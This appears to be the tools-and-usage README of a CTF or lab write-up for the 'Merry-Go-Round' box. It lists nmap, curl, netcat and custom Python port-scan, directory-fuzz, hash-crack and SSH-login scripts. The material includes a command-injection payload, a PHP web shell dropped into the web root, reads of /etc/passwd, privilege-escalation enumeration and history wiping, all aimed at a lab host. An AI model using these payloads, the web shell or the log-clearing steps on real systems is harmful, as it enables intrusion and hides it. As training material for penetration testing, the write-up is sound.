<div align="center">

# 🧰 Tools & Usage

**What to install, what ships with Kali, and how to drive every tool used on Merry-Go-Round.**

`10.150.150.100` · `Ubuntu 18.04` · `4/4 flags`

</div>

---

Legend:

- ✅ **used in this engagement** - the tool actually ran against the target
- 🔁 **related tool** - not used here, but it is the standard tool for the same job (included so the repo is useful to anyone replaying it)

---

## ⚡ Installation

Kali Linux Rolling ships with almost everything. This is the full setup:

```bash
# what we installed / confirmed on the attacking machine
sudo apt update
sudo apt install -y nmap curl netcat-traditional python3 python3-pip
python3 -m pip install paramiko

# optional: the "related" tools for the same steps
sudo apt install -y gobuster ffuf hashcat john sshpass
```

| Tool | Version seen | Used | Job |
| :--- | :--- | :--: | :--- |
| `nmap` | 7.80 | ✅ | port and service discovery |
| `curl` | 8.x | ✅ | every HTTP request |
| `nc` (netcat) | - | ✅ | raw TCP banner grabbing |
| `python3` | 3.6.9 (target) | ✅ | custom scanners, fuzzer, JWT work |
| `paramiko` | 5.1.0 | ✅ | scripted SSH authentication |
| `base64`, `md5sum`, `sha1sum`, `sha256sum` | coreutils | ✅ | decoding and hashing |
| `php` | 7.x (target) | ✅ | the web shell dropped in `/var/www/html` |
| `gobuster` / `ffuf` | - | 🔁 | directory brute force (we used a python fuzzer) |
| `hashcat` / `john` | - | 🔁 | hash cracking (we matched against a wordlist in python) |
| `sshpass` | - | 🔁 | non-interactive SSH (we used paramiko) |

---

## 🛰️ nmap ✅

**What it does:** the network mapper - finds live hosts, open ports, services, versions and sometimes vulnerabilities.

```bash
nmap [scan type] [options] <target>
```

**Flags worth knowing**

| Flag | Meaning |
| :--- | :--- |
| `-sT` | TCP connect scan (works without root) |
| `-sS` | TCP SYN scan (faster, needs root) |
| `-sV` | version detection on open ports |
| `-Pn` | skip host discovery, treat host as up |
| `-p22,80,5000` / `-p-` | specific ports / all 65535 ports |
| `--top-ports 200` | the 200 most common ports |
| `--open` | only show open ports |
| `-T4` | faster timing template |
| `-oN scan.txt` | save normal output to a file |

**How we used it**

```bash
nmap -sT -Pn --top-ports 200 --open -T4 10.150.150.100
nmap -sT -Pn -sV -p22,80,5000 10.150.150.100
```

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
5000/tcp open  http    Werkzeug httpd 1.0.1 (Python 3.6.9)
```

> 💡 The version string is the finding. `Werkzeug` on a network interface means a Flask development server - and development servers bring debug features.

---

## 🔌 netcat ✅

**What it does:** opens raw TCP/UDP connections - the "Swiss army knife" of networking.

```bash
nc <host> <port>          # connect
nc -lvnp 4444             # listen (related: reverse shell handler)
nc -w 3 <host> <port>     # with a timeout
```

**How we used it**

```bash
nc 10.150.150.100 8834
```

```text
>> eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2Vy...
```

> 💡 The service prints a JWT and closes the connection. That banner is what pointed us at the token services.

---

## 🌐 curl ✅

**What it does:** transfers data over HTTP(S) - the command-line browser.

```bash
curl [options] <url>
```

| Flag | Meaning |
| :--- | :--- |
| `-s` | silent (no progress bar) |
| `-i` | include response headers |
| `-d 'a=b'` | send a POST body |
| `-H 'Header: value'` | add a request header (cookies, content type) |
| `--data-urlencode 'k=v'` | URL-encode the body - keeps `;`, spaces and quotes intact |
| `-o file` | write the response to a file |
| `-L` | follow redirects |
| `-k` | ignore TLS certificate errors |
| `-w "%{http_code}"` | print the status code |

**How we used it**

```bash
curl -s -i http://10.150.150.100/                       # headers + body
curl -s http://10.150.150.100:5000/                     # the login form
curl -s -d '' http://10.150.150.100:5000/authenticate   # force a traceback
curl -s -i -d 'uname=john&psw=POjvr8RJwxwujKSe' http://10.150.150.100:5000/authenticate
curl -s -H 'Cookie: role=b7ea...c06' http://10.150.150.100:5000/landing
curl -s -H 'Cookie: role=b7ea...c06' --data-urlencode 'target=127.0.0.1; id' http://10.150.150.100:5000/landing
```

> 💡 `--data-urlencode` is the difference between a payload that arrives intact and one that is mangled by the shell or by curl's own parsing.

---

## 🐍 python3 ✅

**What it does:** everything the other tools do not. We wrote three small scripts instead of fighting with tool output.

### `portscan.py` - threaded connect scan

```python
import socket, concurrent.futures
HOST = "10.150.150.100"

def check(p):
    s = socket.socket(); s.settimeout(0.6)
    try:
        return p if s.connect_ex((HOST, p)) == 0 else None
    finally:
        s.close()

with concurrent.futures.ThreadPoolExecutor(max_workers=400) as ex:
    for port in ex.map(check, range(1, 65536)):
        if port:
            print("OPEN", port)
```

```bash
python3 portscan.py
```

### `dirfuzz.py` - directory brute force

```python
import sys, urllib.request, urllib.error, concurrent.futures

base, words = sys.argv[1], [w.strip() for w in open(sys.argv[2]) if w.strip()]

def check(w):
    try:
        r = urllib.request.urlopen(f"{base}/{w}", timeout=6)
        return (w, r.status)
    except urllib.error.HTTPError as e:
        return (w, e.code) if e.code != 404 else None
    except Exception:
        return None

with concurrent.futures.ThreadPoolExecutor(max_workers=60) as ex:
    for res in ex.map(check, words):
        if res:
            print(res[1], f"{base}/{res[0]}")
```

```bash
python3 dirfuzz.py http://10.150.150.100:5000 common.txt
```

### `crack.py` - hash matching against a wordlist

```python
import hashlib, sys
wordlist, hashes = sys.argv[1], sys.argv[2]
algos = {32: "md5", 40: "sha1", 64: "sha256", 128: "sha512"}

for h in open(hashes).read().split():
    algo = algos.get(len(h))
    if not algo:
        continue
    for w in open(wordlist, encoding="utf-8", errors="ignore"):
        w = w.rstrip("\r\n")
        if getattr(hashlib, algo)(w.encode()).hexdigest() == h:
            print(h[:12], "->", w)
            break
```

```bash
python3 crack.py common-passwords.txt hashes.txt
```

```text
ebd556e6dfc9 -> sun
a723e3dfb497 -> animals
6925be9e97a1 -> sybil
430468b39379 -> sparrows
f6b7cc689a8d -> xfer
```

---

## 🔑 paramiko ✅

**What it does:** a pure-python SSH client - useful when you want to script login attempts instead of typing them.

```bash
python3 -m pip install paramiko
```

```python
import paramiko
for user in ["happy", "root"]:
    for pw in ["password", "toor"]:
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            c.connect("10.150.150.100", 22, username=user, password=pw,
                      timeout=5, allow_agent=False, look_for_keys=False)
            print("SUCCESS", user, pw)
        except paramiko.AuthenticationException:
            pass
        finally:
            c.close()
```

> 💡 The SSH server answers `publickey,password` - checking credentials without an interactive prompt is exactly what paramiko is for.

---

## 🧮 base64 · md5sum · sha1sum · sha256sum ✅

**What they do:** decode base64 and compute hashes - the whole of the token and cookie work.

```bash
# decode the payload of a JWT
echo 'eyJ1c2VyIjoiaXRzbWUiLCJwYXNzIjoiZWJkNTU2ZTZkZmM5OWRiZWQyOTY3NWNlMWM2YzY4ZTUifQ==' | base64 -d

# identify and verify hashes
echo -n sun | md5sum
echo -n sparrows | sha1sum
echo -n 'john:admin' | sha256sum
```

```text
ebd556e6dfc99dbed29675ce1c6c68e5  -
430468b39379bf01dfff499f5e1b0f07a64585b1  -
b7ea426b84a5a44ddeabcd2cdc0f6e42a4fd65be4756beeb5ebeb5cc73c23c06  -
```

> 💡 `-n` matters: without it `echo` adds a newline and the hash is wrong.

---

## 🔁 Related tools (same job, not used here)

### gobuster / ffuf - directory brute force

```bash
gobuster dir -u http://10.150.150.100:5000 -w /usr/share/wordlists/dirb/common.txt
ffuf -u http://10.150.150.100:5000/FUZZ -w common.txt
```

### hashcat / john - hash cracking

```bash
hashcat -m 0 -a 0 hashes.txt common-passwords.txt     # -m 0 = md5
john --format=raw-md5 --wordlist=common-passwords.txt hashes.txt
```

### sshpass - non-interactive SSH

```bash
sshpass -p 'password' ssh user@10.150.150.100
```

### php - the web shell

```php
<?php system($_GET["c"]); ?>
```

```bash
curl -s 'http://10.150.150.100/x.php?c=id'
```

---

## 📋 Quick reference card

```bash
# scan
nmap -sT -Pn --top-ports 200 --open -T4 10.150.150.100
nmap -sT -Pn -sV -p22,80,5000 10.150.150.100
python3 portscan.py

# web
curl -s -i http://10.150.150.100/
python3 dirfuzz.py http://10.150.150.100:5000 common.txt
curl -s -d '' http://10.150.150.100:5000/authenticate

# tokens
nc 10.150.150.100 8834
echo '<jwt payload>' | base64 -d
python3 crack.py common-passwords.txt hashes.txt

# auth
curl -s -i -d 'uname=john&psw=POjvr8RJwxwujKSe' http://10.150.150.100:5000/authenticate
echo -n 'john:admin' | sha256sum
curl -s -H 'Cookie: role=<hash>' http://10.150.150.100:5000/landing

# rce
curl -s -H 'Cookie: role=<hash>' --data-urlencode 'target=127.0.0.1; id' http://10.150.150.100:5000/landing

# local
id; cat /etc/passwd; ps aux; sudo -n -l
find / -perm -4000 -type f 2>/dev/null
find / -writable -type d 2>/dev/null

# pivot
printf '%s' '<?php system($_GET["c"]); ?>' > /var/www/html/x.php
curl -s 'http://10.150.150.100/x.php?c=id'
sudo -n -l; sudo -n id; sudo -n cat /home/happy/flag75.txt

# cleanup
rm -f /var/www/html/x.php; ls -la /var/www/html
history -c; unset HISTFILE
```

---

<div align="center">

`▰▰▰▰▰▰▰▰▰▰` **HAPPY HACKING** `▰▰▰▰▰▰▰▰▰▰`

</div>
